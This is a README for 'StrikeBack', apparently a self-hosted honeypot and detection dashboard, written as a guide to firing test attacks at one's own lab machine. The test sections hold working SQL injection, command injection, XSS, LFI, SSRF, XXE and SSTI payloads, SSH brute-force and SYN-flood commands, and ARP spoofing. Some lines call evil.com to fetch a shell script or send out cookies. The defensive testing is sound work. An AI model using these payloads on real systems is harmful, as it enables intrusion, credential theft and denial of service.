# ⚡ StrikeBack — Linux/Kali Edition
## Defender IP: 127.0.0.1 | Demo Mode: OFF | Dashboard: Empty Until Attacked

---

## ⚡ QUICK START (3 commands)

```bash
tar xzf strikeback-linux.tar.gz
cd strikeback-linux
sudo bash scripts/install.sh
```

Open browser: **http://127.0.0.1:3000**
Dashboard will be completely empty. That is correct — it only shows data when attacked.

---

## 📋 WHAT THIS SYSTEM DOES

| Role | Machine | Description |
|------|---------|-------------|
| **DEFENDER** | Your Kali (127.0.0.1) | Runs StrikeBack — detects, displays, strikes back |
| **ATTACKER** | Separate machine | Sends attacks to your Kali machine |

> Your Kali machine NEVER attacks itself. It only defends.
> All attack commands in this guide run from the **attacker machine**.

---

## ✅ STEP 1 — VERIFY INSTALLATION

After running `install.sh`, check everything is working:

```bash
# Check all 6 containers are healthy
sudo docker-compose ps

# You should see these containers all "Up":
#   sb-postgres       Up (healthy)
#   sb-honeypot       Up (healthy)
#   sb-cowrie         Up
#   sb-cowrie-bridge  Up
#   sb-backend        Up (healthy)
#   sb-frontend       Up

# Test the API directly
curl http://127.0.0.1:8000/health
# Expected: {"status":"ok","linux":true,"defender_ip":"127.0.0.1","demo_mode":false}

# Open dashboard
firefox http://127.0.0.1:3000
# OR: xdg-open http://127.0.0.1:3000
```

---

## 🌐 SERVICE MAP

| Service | URL | What it does |
|---------|-----|--------------|
| **Dashboard** | http://127.0.0.1:3000 | SOC dashboard — live attacks, StrikeBack |
| **API** | http://127.0.0.1:8000 | FastAPI backend |
| **API Docs** | http://127.0.0.1:8000/docs | Interactive Swagger UI |
| **HTTP Honeypot** | http://127.0.0.1:8080 | Fake web app — traps attackers |
| **SSH Honeypot** | ssh root@127.0.0.1 -p 2222 | Cowrie — accepts any password |

---

## 🧪 STEP 2 — RUN THE AUTOMATED TEST SUITE

The easiest way to test everything. Run from your Kali machine:

```bash
sudo bash scripts/test_attacks.sh
```

This fires 14 different attack types and shows detection status for each.
Watch http://127.0.0.1:3000 update in real-time as each attack is detected.

---

## 🔴 STEP 3 — MANUAL ATTACKS (from attacker machine)

Find your Kali machine's network IP first:

```bash
# Run this on your Kali machine
ip addr show | grep "inet " | grep -v 127
# Example output: inet 192.168.1.50/24
# Your KALI_IP = 192.168.1.50
```

Set this variable on your **attacker machine**:

```bash
KALI="192.168.1.50"   # replace with your actual Kali IP
```

---

### ══════════════════════════════════════
### 1️⃣  PORT SCAN
### ══════════════════════════════════════

```bash
# Basic SYN scan
sudo nmap -sS $KALI

# Full version scan
sudo nmap -sS -sV -p 1-10000 -T4 $KALI

# Stealth scans (all detected separately)
sudo nmap -sN $KALI          # NULL scan
sudo nmap -sX $KALI          # XMAS scan
sudo nmap -sF $KALI          # FIN scan

# Aggressive with OS detection
sudo nmap -A -T4 $KALI
```

**Dashboard shows:** `PORT_SCAN` · blue · severity: medium

---

### ══════════════════════════════════════
### 2️⃣  SQL INJECTION
### ══════════════════════════════════════

```bash
# Classic OR bypass
curl "http://$KALI:8080/login?username=admin'+OR+1=1--&password=x"

# UNION SELECT
curl "http://$KALI:8080/search?q=1'+UNION+SELECT+username,password+FROM+users--"

# Time-based blind
curl "http://$KALI:8080/search?q=1';+SELECT+SLEEP(5)--"

# POST body injection
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\''--","password":"x"}'

# Automated SQLMap
sqlmap -u "http://$KALI:8080/search?q=test" --dbs --batch --level=2
```

**Dashboard shows:** `SQL_INJECTION` · orange · severity: high

---

### ══════════════════════════════════════
### 3️⃣  COMMAND INJECTION  ⚡ AUTO-BLOCK
### ══════════════════════════════════════

```bash
curl "http://$KALI:8080/search?q=;cat+/etc/passwd"
curl "http://$KALI:8080/search?q=|id"
curl "http://$KALI:8080/api/data?cmd=\$(whoami)"
curl "http://$KALI:8080/search?q=%60uname+-a%60"
curl "http://$KALI:8080/api/data?x=;wget+http://evil.com/shell.sh"
```

**Dashboard shows:** `COMMAND_INJECTION` · red · severity: **CRITICAL**
**⚡ AUTO-STRIKEBACK fires in 0.3 seconds — attacker IP is blocked automatically**

---

### ══════════════════════════════════════
### 4️⃣  XSS ATTACKS
### ══════════════════════════════════════

```bash
curl "http://$KALI:8080/search?q=<script>alert(document.cookie)</script>"
curl "http://$KALI:8080/search?q=<img src=x onerror=alert(1)>"
curl "http://$KALI:8080/search?q=<svg onload=fetch('http://evil.com/?c='+document.cookie)>"
curl "http://$KALI:8080/login?next=javascript:alert(1)"
```

**Dashboard shows:** `XSS_ATTEMPT` · yellow · severity: medium

---

### ══════════════════════════════════════
### 5️⃣  LFI / PATH TRAVERSAL
### ══════════════════════════════════════

```bash
curl "http://$KALI:8080/search?file=../../../../etc/passwd"
curl "http://$KALI:8080/api/data?path=../../../etc/shadow"
curl "http://$KALI:8080/search?include=/proc/self/environ"
curl "http://$KALI:8080/api/data?doc=../../var/www/html/config.php"
```

**Dashboard shows:** `LFI_ATTEMPT` · orange · severity: high

---

### ══════════════════════════════════════
### 6️⃣  SSRF
### ══════════════════════════════════════

```bash
curl "http://$KALI:8080/api/data?url=http://127.0.0.1:5432/"
curl "http://$KALI:8080/search?url=http://169.254.169.254/latest/meta-data/"
curl "http://$KALI:8080/api/data?fetch=http://localhost:6379"
```

**Dashboard shows:** `SSRF_ATTEMPT` · orange · severity: high

---

### ══════════════════════════════════════
### 7️⃣  XXE
### ══════════════════════════════════════

```bash
curl -X POST "http://$KALI:8080/api/data" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
```

**Dashboard shows:** `XXE_ATTEMPT` · purple · severity: high

---

### ══════════════════════════════════════
### 8️⃣  SSTI (Template Injection)
### ══════════════════════════════════════

```bash
curl "http://$KALI:8080/search?name={{7*7}}"
curl "http://$KALI:8080/search?template=\${7*7}"
curl "http://$KALI:8080/api/data?q={{config.__class__.__init__.__globals__}}"
```

**Dashboard shows:** `SSTI_ATTEMPT` · pink · severity: high

---

### ══════════════════════════════════════
### 9️⃣  NoSQL INJECTION
### ══════════════════════════════════════

```bash
curl -X POST "http://$KALI:8080/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$gt":""},"password":{"$ne":null}}'

curl "http://$KALI:8080/api/data?filter={\"\$where\":\"function(){return+true}\"}"
```

**Dashboard shows:** `NOSQL_INJECTION` · orange · severity: high

---

### ══════════════════════════════════════
### 🔟  DIRECTORY BRUTE FORCE
### ══════════════════════════════════════

```bash
# Manual loop
for path in .env .git wp-admin phpmyadmin admin.php config.php \
            backup.sql .htpasswd server-status robots.txt; do
  curl -s "http://$KALI:8080/$path" -o /dev/null
  echo "Tried: $path"
done

# Gobuster (install: apt install gobuster)
gobuster dir -u "http://$KALI:8080" \
  -w /usr/share/wordlists/dirb/common.txt -t 20 -q

# Dirb
dirb "http://$KALI:8080" /usr/share/wordlists/dirb/common.txt -S
```

**Dashboard shows:** `DIR_BRUTEFORCE` · yellow · severity: medium

---

### ══════════════════════════════════════
### 1️⃣1️⃣  SCANNER DETECTION
### ══════════════════════════════════════

```bash
# Nikto full scan
nikto -h "http://$KALI:8080"

# Fake scanner User-Agents (instant detection)
curl "http://$KALI:8080/" -A "sqlmap/1.7"
curl "http://$KALI:8080/" -A "Nikto/2.1.6"
curl "http://$KALI:8080/" -A "gobuster/3.0"
curl "http://$KALI:8080/" -A "Metasploit/6.0"
```

**Dashboard shows:** `SCANNER_DETECTED` · grey · severity: medium

---

### ══════════════════════════════════════
### 1️⃣2️⃣  SSH BRUTE FORCE (Cowrie)
### ══════════════════════════════════════

```bash
# Manual SSH (Cowrie accepts ANY password)
ssh -p 2222 -o StrictHostKeyChecking=no root@$KALI
# Type any password → you're in
# Now type real commands inside:
ls /
cat /etc/passwd
whoami
uname -a
wget http://evil.com/malware.sh

# Hydra brute force
hydra -l root -P /usr/share/wordlists/rockyou.txt \
  -t 4 -s 2222 $KALI ssh

# Medusa brute force
medusa -h $KALI -u root \
  -P /usr/share/wordlists/rockyou.txt \
  -M ssh -n 2222 -t 4
```

**Dashboard shows:** `BRUTE_FORCE` + `SSH_COMMAND` events

---

### ══════════════════════════════════════
### 1️⃣3️⃣  SYN FLOOD  ⚡ AUTO-BLOCK
### ══════════════════════════════════════

```bash
# hping3 SYN flood (needs root on attacker)
sudo hping3 -S --flood -p 80 $KALI

# With spoofed random source IPs
sudo hping3 -S --flood --rand-source -p 80 $KALI

# Stop: Ctrl+C  (run for 3-5 seconds only)
```

**Dashboard shows:** `SYN_FLOOD` · red · severity: **CRITICAL**
**⚡ AUTO-STRIKEBACK fires — attacker IP is blocked**

---

### ══════════════════════════════════════
### 1️⃣4️⃣  ARP SPOOFING (detected by scapy)
### ══════════════════════════════════════

```bash
# arpspoof (from attacker machine)
sudo arpspoof -i eth0 -t $KALI <gateway-ip>

# bettercap
sudo bettercap -eval "net.probe on; arp.spoof on"
```

**Dashboard shows:** `ARP_SPOOFING` · red · severity: **CRITICAL** → AUTO-BLOCK

---

## 🛡️ STEP 4 — USE STRIKEBACK ACTIONS

### From the dashboard (http://127.0.0.1:3000):

1. **Click any red IP address** in the Live Attacks table → auto-fills Target IP box
2. **Click a StrikeBack button:**

| Button | Real Linux Command | What Happens |
|--------|-------------------|--------------|
| ⛔ BLOCK | `iptables -I INPUT -s IP -j DROP` | Drops all traffic from attacker |
| 🔒 ISOLATE | All 4 chains bidirectional DROP | Total network lockout |
| 🕸 TARPIT | `iptables REJECT --reject-with tcp-reset` | TCP RST all connections |
| 🐢 THROTTLE | `tc qdisc htb rate 64kbit` | Bandwidth cap 64kbps |
| 📉 RATE LIMIT | `iptables hashlimit 10/sec` | Max 10 TCP pkts/second |
| 🕳 BLACKHOLE | `ip route add blackhole IP/32` | Kernel-level null route |
| ↪ REDIRECT | `iptables -t nat PREROUTING → :8080` | Attacker sent to honeypot |
| 🍯 HONEYTRAP | DB tag + fake responses | Attacker gets canary data |
| 🎭 FAKE RESP | Canary token injected | Track if data is exfiltrated |
| 🔍 SCAN BACK | `nc -zv -w 1 IP port` × 16 ports | Passive recon of attacker |
| ✂ RESET CONN | `ss -K dst IP` | Kill all live sessions |
| 🏷 TAG | DB annotation | Flag for analyst review |
| 📋 REPORT | DB query | Full threat score + history |
| ✅ UNBLOCK | `iptables -D` all rules | Remove all blocks |
| 🌍 GEO BLOCK | `ipset add geo_block IP` | Geographic IP deny |

3. **BULK actions** — Click BULK BLOCK / BULK ISOLATE / BULK THROTTLE to apply to ALL active IPs at once.

---

## 🔧 STEP 5 — STRIKEBACK VIA CURL (no dashboard needed)

```bash
ATTACKER="192.168.1.100"   # replace with real attacker IP

# Block
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"block\"}"

# Full isolate
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"isolate\"}"

# Throttle to 64kbps
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"throttle\"}"

# Tarpit (TCP RST)
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"tarpit\"}"

# Blackhole (null route)
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"blackhole\"}"

# Rate limit
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"rate_limit\"}"

# Passive recon of attacker
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"scan_back\"}"

# Threat report
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"report\"}"

# Unblock
curl -X POST http://127.0.0.1:8000/api/strike \
  -H "Content-Type: application/json" \
  -d "{\"ip\":\"$ATTACKER\",\"action\":\"unblock\"}"
```

---

## 📊 STEP 6 — READ DATA VIA API

```bash
# All detected attacks (latest first)
curl http://127.0.0.1:8000/api/attacks | python3 -m json.tool | head -80

# Metrics summary
curl http://127.0.0.1:8000/api/metrics | python3 -m json.tool

# Blocked IPs (with iptables rules active)
curl http://127.0.0.1:8000/api/blocked-ips | python3 -m json.tool

# StrikeBack action log
curl http://127.0.0.1:8000/api/strikeback-log | python3 -m json.tool

# Threat intelligence (scored adversaries)
curl http://127.0.0.1:8000/api/threat-intel | python3 -m json.tool

# Full report for one IP
curl http://127.0.0.1:8000/api/threat-intel/192.168.1.100 | python3 -m json.tool

# Interactive API docs
firefox http://127.0.0.1:8000/docs
```

---

## 💉 INJECT ANY EVENT MANUALLY (instant test)

No attacker machine needed — inject any attack type directly:

```bash
# Port scan
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"10.0.0.1","attack_type":"PORT_SCAN","severity":"medium","summary":"Nmap test injection"}'

# SQL injection
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"10.0.0.2","attack_type":"SQL_INJECTION","severity":"high","summary":"SQLi: UNION SELECT test"}'

# Command injection (triggers auto-block!)
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"10.0.0.3","attack_type":"COMMAND_INJECTION","severity":"critical","summary":"CMD: ;cat /etc/shadow"}'

# SYN flood (triggers auto-block!)
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"10.0.0.4","attack_type":"SYN_FLOOD","severity":"critical","summary":"SYN flood: 500 pkts/s"}'

# Deserialization (triggers auto-block!)
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"10.0.0.5","attack_type":"DESERIALIZATION","severity":"critical","summary":"Java deserialization: rO0AB payload"}'
```

Any event with **severity=critical** triggers auto-block within 0.3 seconds.

---

## 🔧 TROUBLESHOOTING

### Dashboard shows "Disconnected"
```bash
sudo docker-compose logs backend --tail=30
sudo docker-compose restart backend
# Wait 30 seconds, refresh dashboard
```

### iptables buttons don't work / "command not found"
```bash
# Verify privileged mode is active
sudo docker inspect sb-backend | grep -i "privileged"
# Must show: "Privileged": true

# Test iptables inside container
sudo docker exec sb-backend iptables -L INPUT --line-numbers | head
```

### No attacks showing from real traffic
```bash
# 1. Check honeypot is logging
sudo docker exec sb-backend cat /var/log/honeypot/events.log | tail -5

# 2. Send a manual test hit to honeypot
curl "http://127.0.0.1:8080/search?q=test"

# 3. Check honeypot log updated
sudo docker exec sb-backend cat /var/log/honeypot/events.log | tail -2

# 4. Wait up to 2 seconds for detection engine to pick it up
# If still nothing, inject manually:
curl -X POST http://127.0.0.1:8000/internal/event \
  -H "Content-Type: application/json" \
  -d '{"src_ip":"1.2.3.4","attack_type":"HONEYPOT_HIT","severity":"low","summary":"manual test"}'
```

### SSH Honeypot not accepting connections
```bash
sudo docker-compose logs cowrie --tail=20
# Try:
ssh -p 2222 -o StrictHostKeyChecking=no -o PasswordAuthentication=yes root@127.0.0.1
```

### View live logs
```bash
# Backend (API + detection engine)
sudo docker-compose logs -f backend

# Honeypot
sudo docker-compose logs -f honeypot

# All services
sudo docker-compose logs -f
```

### Hard reset (wipe all data, start fresh)
```bash
sudo docker-compose down -v
sudo docker-compose up --build -d
```

### After reboot
```bash
cd strikeback-linux
sudo docker-compose up -d
```

---

## 📁 PROJECT STRUCTURE

```
strikeback-linux/
├── docker-compose.yml          ← 6 Docker services
├── scripts/
│   ├── install.sh              ← One-command setup
│   └── test_attacks.sh         ← 14-attack test suite
├── backend/
│   ├── Dockerfile
│   ├── requirements.txt
│   ├── main.py                 ← FastAPI + 15 real StrikeBack actions
│   └── detection.py            ← Detection engine (DEMO_MODE=OFF)
├── frontend/
│   ├── Dockerfile
│   ├── package.json
│   ├── vite.config.js
│   ├── index.html
│   └── src/
│       ├── main.jsx
│       ├── App.jsx             ← Full SOC dashboard
│       └── index.css
├── honeypot/
│   ├── Dockerfile
│   ├── requirements.txt
│   ├── honeypot.py             ← HTTP honeypot on :8080
│   ├── cowrie.cfg              ← Cowrie SSH config
│   └── cowrie_bridge.py        ← Cowrie logs → events.log
└── postgres/
    └── init.sql
```

---

## ⚡ 60-SECOND DEMO SCRIPT

Run this from your attacker machine to see everything working:

```bash
KALI="127.0.0.1"   # change to your Kali IP if running from different machine
T="http://$KALI:8080"

echo "Starting StrikeBack demo..."

curl -s "$T/search?q='+UNION+SELECT+1,2--" -o /dev/null && echo "[1] SQLi sent"
sleep 1
curl -s "$T/search?q=<script>alert(1)</script>" -o /dev/null && echo "[2] XSS sent"
sleep 1
curl -s "$T/search?file=../../../../etc/passwd" -o /dev/null && echo "[3] LFI sent"
sleep 1
curl -s "$T/search?q=;cat+/etc/passwd" -o /dev/null && echo "[4] CMD injection → auto-block!"
sleep 2
curl -s "$T/api/data?url=http://169.254.169.254/" -o /dev/null && echo "[5] SSRF sent"
sleep 1
curl -s "$T/" -A "sqlmap/1.7" -o /dev/null && echo "[6] Scanner UA detected"
sleep 1
for p in .env .git wp-admin phpmyadmin backup.sql; do
  curl -s "$T/$p" -o /dev/null
done && echo "[7] Dir bruteforce sent"

echo ""
echo "Done! Check dashboard: http://127.0.0.1:3000"
echo ""
curl http://127.0.0.1:8000/api/metrics | python3 -m json.tool
```
